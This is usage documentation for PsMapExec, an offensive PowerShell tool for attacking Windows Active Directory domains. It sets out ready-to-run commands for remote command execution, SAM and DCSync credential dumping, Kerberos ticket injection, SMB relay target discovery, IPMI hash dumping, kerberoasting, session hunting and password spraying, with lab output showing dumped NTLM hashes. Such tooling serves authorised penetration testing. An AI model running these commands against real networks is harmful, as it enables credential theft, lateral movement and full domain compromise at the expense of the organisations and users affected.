## Introduction

## Contents

### 🔗 Table of Contents

- [Command Execution](#command-execution)  
- [DCSync](#dcsync)  
- [Inject](#inject)  
- [GenRelayList / SMB Signing](#genrelaylist--smb-signing)  
- [IPMI](#ipmi)  
- [Kerberoast](#kerberoast)  
- [MSSQL](#mssql)  
- [Session Hunter](#session-hunter)  
- [Spray](#spray)

&nbsp;

&nbsp;

# Command Execution Methods

The following methods support command execution and running modules on target systems:

* MSSQL
* SMB
* SessionHunter
* WinRM
* WMI

### Authentication Types

When `-Command` and `-Module` are omitted, PsMapExec will simply check the provided or current user credentials against the specified target systems for administrative access over the specified method.

```powershell
# Current user
PsMapExec [Method] -Targets All

# With Password
PsMapExec [Method] -Targets All -Username [Username] -Password [Password]

# With Hash
PsMapExec [Method] -Targets All -Username [Username] -Hash [NTLM/RC4/AES256]

# With Ticket
PsMapExec [Method] -Targets All -Ticket [doI.. OR Path to ticket file]

# Local Authentication (WMI and MSSQL only) (Password auth only)
PsMapExec WMI -Targets All -Username Administrator -Password Password -LocalAuth
```

### Command Execution

All currently supported command execution methods support the `-Command`  parameter. The command parameter can be appended to the above Authentication Types to execute given commands as a specified or current user.

```powershell
PsMapExec [Method] -Targets All -Command "whoami"
```
```
PS > PsMapExec wmi -Targets All -Command "whoami"

WMI   10.10.10.5      SRV2012.security.local        Windows Server 2012 R2 Standard   [+] SUCCESS
security\moe

WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
security\moe
```

### Module Execution

All currently supported command execution methods support the `-Module`  parameter. The module parameter can be appended to the Authentication Types to execute given modules as a specified or current user.

```powershell
# Syntax example
PsMapExec [Method] -Targets All -Module [Module]
```
```
PS C:\Users\moe> PsMapExec smb -Targets "MSSQL*" -Module sam -ShowOutput

SMB   10.10.10.17     MSSQL01.security.local        Windows Server 2022 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
MSSQL_Admin:1000:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::

SMB   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
```

&nbsp;

&nbsp;

# DCSync

Performs DCSync against specified Domain Controller(s). Output is stored in `$pwd\PME\DCSync\DCSync_Full_Dump` unless a specific user is targeted in which case data is stored in `$pwd\PME\DCSync\DCSync_User_Dump`

```powershell
# Target a specific DC
PsMapExec dcsync -Targets DC01.security.local -ShowOutput

# Target all DCs (Syncs all accounts, on all DCs)(Should probably disallow this)
PsMapExec dcsync -Targets DCs -ShowOutput
```

### Example Output 
```
PS > PsMapExec dcsync -Targets DC01.security.local -ShowOutput

DCSync   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

SECURITY-CA$::aad3b435b51404eeaad3b435b51404ee:6e0028f4965e20e922fde677e40f9831:::
krbtgt::aad3b435b51404eeaad3b435b51404ee:bca1f3ee9cb3b27da08a2d754fffff7d:::
WS-APPLOCKER$::aad3b435b51404eeaad3b435b51404ee:8d827964afd7526ebd1c9fddbd85f899:::
MSSQL02$::aad3b435b51404eeaad3b435b51404ee:b58cff1e40f33c061af24cd485a07f33:::
WS07$::aad3b435b51404eeaad3b435b51404ee:7ed1fcc31ab5610452604c4644b3c7e0:::
SRV2012$::aad3b435b51404eeaad3b435b51404ee:d167e284b82d44414b3eb49cab3c98db:::
Administrator::aad3b435b51404eeaad3b435b51404ee:602f5c34346bc946f9ac2c0922cd9ef6:::

Parsing Results

[*] Parsed NTDS files stored in C:\Users\moe\PME\DCSync\DCSync_Full_Dump
```

It is also possible to only sync a single user. It is highly recommended to ensure when doing so, to append the domain netbios name to the username.


```powershell
PsMapExec dcsync -Targets DC01.security.local -option "dcsync:security\krbtgt" -ShowOutput
```
### Example Output (Single User)
```
PS > PsMapExec dcsync -Targets DC01.security.local -option "dcsync:security\krbtgt" -ShowOutput

DCSync   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

< -- Snip -->

** SAM ACCOUNT **

SAM Username         : krbtgt
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00000202 ( ACCOUNTDISABLE NORMAL_ACCOUNT )
Account expiration   : 
Password last change : 17/05/2025 11:36:26
Object Security ID   : S-1-5-21-1201573619-2117991115-2379797238-502
Object Relative ID   : 502

Credentials:
  Hash NtLm: bca1f3ee9cb3b27da08a2d754fffff7d
    ntlm- 0: bca1f3ee9cb3b27da08a2d754fffff7d
    lm  - 0: 327d0b3e9bd74fc308bef6164bd10393

< -- Snip -->
```


&nbsp;

&nbsp;

# Inject

A simple method, Inject is used to inject a kerberos ticket in memory. There are two primary reasons for performing this method:


* You do not have any kerberos tickets already in memory, for example when working from a non-domain joined system
* You wish to revert to different "credentials" after performing impersonation in PsMapExec

### Ticket

A base64 encoded Kerberos ticket can be supplied to the `-Ticket` parameter either directly into the console or can be loaded from file.


```powershell
PsMapExec Inject -Ticket "doIhsj..."
PsMapExec Inject -Ticket "C:\ticket.txt"
```

### Username and Hash

A username and hash combination can also be provided for authentication. The following hashes are currently accepted:

* RC4 / NT
* NTLM
* AES256 HMAC&#x20;


```powershell
PsMapExec Inject -Username [User] -Hash [Hash] -Domain [Domain]
```

### Username and Password

Traditional username and password combination is also supported.


```powershell
PsMapExec Inject -Username [User] -Password [Password] -Domain [Domain]
```

### Example Output
```
PS > klist

Current LogonId is 0:0xb7ed6

#0>	Client: Moe @ SECURITY.LOCAL
	Server: krbtgt/SECURITY.LOCAL @ SECURITY.LOCAL
	KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
	Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize 
	Start Time: 5/23/2025 8:20:30 (local)
	End Time:   5/23/2025 18:20:30 (local)
	Renew Time: 5/30/2025 8:20:30 (local)
	Session Key Type: AES-256-CTS-HMAC-SHA1-96
	Cache Flags: 0x1 -> PRIMARY 
	Kdc Called: 


PS C:\Users\moe> PsMapExec inject -Username administrator -Password Password123!!

[+] Ticket Successfuly Injected

PS > klist

Current LogonId is 0:0xb7ed6

#0>	Client: Administrator @ SECURITY.LOCAL
	Server: krbtgt/SECURITY.LOCAL @ SECURITY.LOCAL
	KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
	Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize 
	Start Time: 5/23/2025 8:21:08 (local)
	End Time:   5/23/2025 18:21:08 (local)
	Renew Time: 5/30/2025 8:21:08 (local)
	Session Key Type: AES-256-CTS-HMAC-SHA1-96
	Cache Flags: 0x1 -> PRIMARY 
	Kdc Called: 
```



&nbsp;

&nbsp;


# GenRelayList / SMB Signing

PsMapExec supports SMB signing checks to determine which specified targets have signing enabled.

Output for systems which do not require SMB signing will be stored in `$pwd\PME\SMB\SigningNotRequired.txt`

### Optional Parameters

| Parameter     | Value  | Description                                      |
|--------------|--------|--------------------------------------------------|
| `-Domain`     | Domain | Set the Domain for which to run against         |
| `-SuccessOnly`| N/A    | Only shows results where SMB signing is not required |


### Usage

```powershell
PsMapExec GenRelayList -Targets All
```

By default, the results are parsed and a list of hostnames are written to disk in the PME folder for all hosts which do not require signing.

### Example Output
```
PS > PsMapExec GenRelayList -Targets All -Domain Security.local

GenRelayList   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [-] SMB Signing Required
GenRelayList   10.10.10.100    DC01.security.local           Windows Server 2022 Standard      [-] SMB Signing Required
GenRelayList   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [+] SMB Signing not Required
GenRelayList   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SMB Signing not Required
GenRelayList   10.10.10.5      SRV2012.security.local        Windows Server 2012 R2 Standard   [+] SMB Signing not Required
GenRelayList   10.10.10.17     MSSQL01.security.local        Windows Server 2022 Standard      [-] SMB Signing Required

Success Count    : 3
Script Completed : 08:18:34
Elapsed Time     : 00:00:01.2651776
```

&nbsp;

&nbsp;

# IPMI

This method will attempt to dump hashes for vulnerable IPMI servers. By default, a built in user list is used unless otherwise specified in which case a user list can be queried from the domain or a single username can be tried against the IPMI server.

Successful hash output is written to `$PWD\PME\IPMI`



### Optional Parameters

| Parameter      | Value           | Description                                              |
|----------------|----------------|----------------------------------------------------------|
| `-Domain`      | Domain          | Target domain to grab targets or a user list from        |
| `-SuccessOnly` | N/A             | Shows only successful attempts to console                |
| `-Option`      | IPMI:DomainUsers| Uses domain users as a user list against IPMI targets    |
| `-Option`      | IPMI:admin      | Specify a single username to try against IPMI targets    |


Standard targeting user the built in user list

```powershell
PsMapExec IPMI -Targets [Targets]
```


Using a list of domain users as a user list, targeting all domain joined systems

```powershell
PsMapExec IPMI -Targets All -Option IPMI:DomainUsers
```


&nbsp;

&nbsp;

# Kerberoast

PsMapExec will now perform kerberoasting. By default, all kerberoastable users are obtained and written to file. All hashes are output to file and split into each file depending on the associated encryption.

Output is stored in: `$PWD\PME\Kerberoast`

### Optional Parameters

| Parameter      | Value              | Description                                                   |
|----------------|--------------------|---------------------------------------------------------------|
| `-Domain`      | Domain             | Set the Domain for which to run against                       |
| `-Option`      | Kerberoast:USER    | Specify a single user to roast rather than all candidate users|
| `-ShowOutput`  | N/A                | Displays hash output to the console                           |

&nbsp;

Obtain all Kerberoastable users from target domain

```powershell
PsMapExec kerberoast -Domain north.sevenkingdoms.local
```


Single user specification

```powershell
PsMapExec Kerberoast -Option Kerberoast:USER
```


# MSSQL



<div style="border:1px solid orange; padding:10px; background-color:#fff3cd; color:#856404; border-radius:4px;">
<strong>Note:</strong> This method is currently under going a rework.</div>


### **Description**


PsMapExec has incorporated support for the MSSQL method, representing a recent addition to its feature set. It is important to acknowledge that this functionality is still in its early stages and may exhibit occasional bugs and inaccuracies. Upcoming revisions are aimed at refining the MSSQL method, with a focus on introducing modules for tasks such as credential retrieval from databases, privilege escalation, and various other attack vectors.

### Authentication Types

The MSSQL module supports the following authentication types

```powershell
# Current user
PsMapExec MSSQL -Targets All

# With Username and Password (Domain authentication)
PsMapExec MSSQL -Targets All -Username [Username] -Password [Password]

# Local Authentication (Authenticates through SQL Server login)
PsMapExec MSSQL -Targets All -Username SA -Password Password123 -LocalAuth
```

### Status messages

Status messages are returned to the console to indicate what level of access we may have to a specified instance.

```powershell
[+] ACCESSIBLE INSTANCE # The instance is accessible, without sysadmin rights
[-] ACCESS DENIED       # Access is denied to the instance
[+] SYSADMIN            # You are a sysadmin on the instance, try executing commands
```

### Command Execution

If you have sysadmin rights you can supply the `-Command` parameter to PsMapExec. ***xp\_cmdshell*** needs to be enabled to perform command execution, if it is not, PsMapExec will attempt to enable it and, after doing so will revert xp\_cmdshell to its original state.

```powershell
PsMapExec MSSQL -Targets All -Command "whoami"
```


&nbsp;

&nbsp;

# Session Hunter

PsMapExec supports Leo4j's [Invoke-SessionHunter](https://github.com/Leo4j/Invoke-SessionHunter). The SessionHunter method identifies systems with privileged or administrative user sessions, checks whether the current or provided user credentials have administrative access, and, if so, continues with command execution.&#x20;

This is an ideal method through which to filter target acquisition to isolate only the most pertinent targets.

### Optional Parameters

| Parameter      | Value       | Description                                                   |
|----------------|-------------|---------------------------------------------------------------|
| `-SuccessOnly` | N/A         | Only shows targets successful and relevant results           |
| `-Domain`      | [Domain]    | Set the Domain for which to run against                      |
| `-Command`     | [Command]   | Will execute commands over WMI on candidate systems          |
| `-Module`      | [Module]    | Will execute specified modules over WMI on candidate systems |

&nbsp;


### Usage

```powershell
# Without command execution (Check Access)
PsMapExec SessionHunter -Targets [Targets]

# With command execution
PsMapExec SessionHunter -Targets [Targets] -Command "whoami"

# With modules
PsMapExec SessionHunter -Targets [Targets] -Module [Module]
```


&nbsp;

&nbsp;


# Spray

The spray module offers various credential spraying techniques. PsMapExec is designed to respect the domain's default account lockout threshold, helping to prevent user lockouts. However, it does **not** account for fine-grained password policies (FGPPs). It’s recommended to verify whether FGPPs are in use within the environment, as they could lead to unintended account lockouts during spraying.


## Usage

### Targets
When using the Spray method, the `-Targets` parameter is used to specify which accounts to perform password spraying on. if `-Targets` is not specified all enabled user accounts for the targeted or current domain will be sprayed against. 

Other values for `-Targets` are supported; as shown below:

```powershell
PsMapExec Spray -Domain Security.local                           # Sprays all users
PsMapExec Spray -Domain Security.local -Targets "All"            # Sprays all users
PsMapExec Spray -Domain Security.local -Targets "C:\Users.txt"   # Sprays users from list (SamAccountNames)
PsMapExec Spray -Domain Security.local -Targets "AdminCount=1"   # Sprays targets which have the attribute AdminCount=1
PsMapExec Spray -Domain Security.local -Targets "Group Name"     # Sprays members of group
```

### Hash
Hash authentication supports NT, LM:NT and AES256 hashes

```powershell
PsMapExec Spray -SprayHash [RC4]
PsMapExec Spray -SprayHash [AES256]
PsMapExec Spray -SprayHash [LM:NT]
```

### Password

```powershell
PsMapExec Spray -SprayPassword [Password]
```

### AccountAsPassword

Sets the password to the username value.

```powershell
PsMapExec Spray -AccountAsPassword
```

### EmptyPassword

Authentication attempts are performed with empty password values.

```powershell
PsMapExec Spray -EmptyPassword
```

### Pre2k

Sprays for Pre2k computer accounts.

```powershell
PsMapExec Spray -Pre2k
```

### SuccessOnly

Displays only successful authentication attempts. This is recommended in large domains as a large number of console writes hinders the speed PowerShell significantly.

```powershell
PsMapExec Spray -SprayPassword [Password] -SuccessOnly
```

### Example Output

```
PS > pme spray -domain security.local -SprayPassword Password123

 - Lockout Threshold  : 20
 - Safety Limit value : 18
 - Removed disabled accounts from spraying

[*] Spraying with password value: Password123

[-] security.local\Administrator
[+] security.local\Moe
[+] security.local\mendez
[+] security.local\yap-yap
[+] security.local\arbiter
[-] security.local\Foehammer
[-] security.local\NobleSix
[+] security.local\Protected


[*] Valid credential pairs 
 
[+] security.local\Moe
[+] security.local\mendez
[+] security.local\yap-yap
[+] security.local\arbiter
[+] security.local\Protected

[*] Output written to C:\Users\moe\PME\Spraying
```

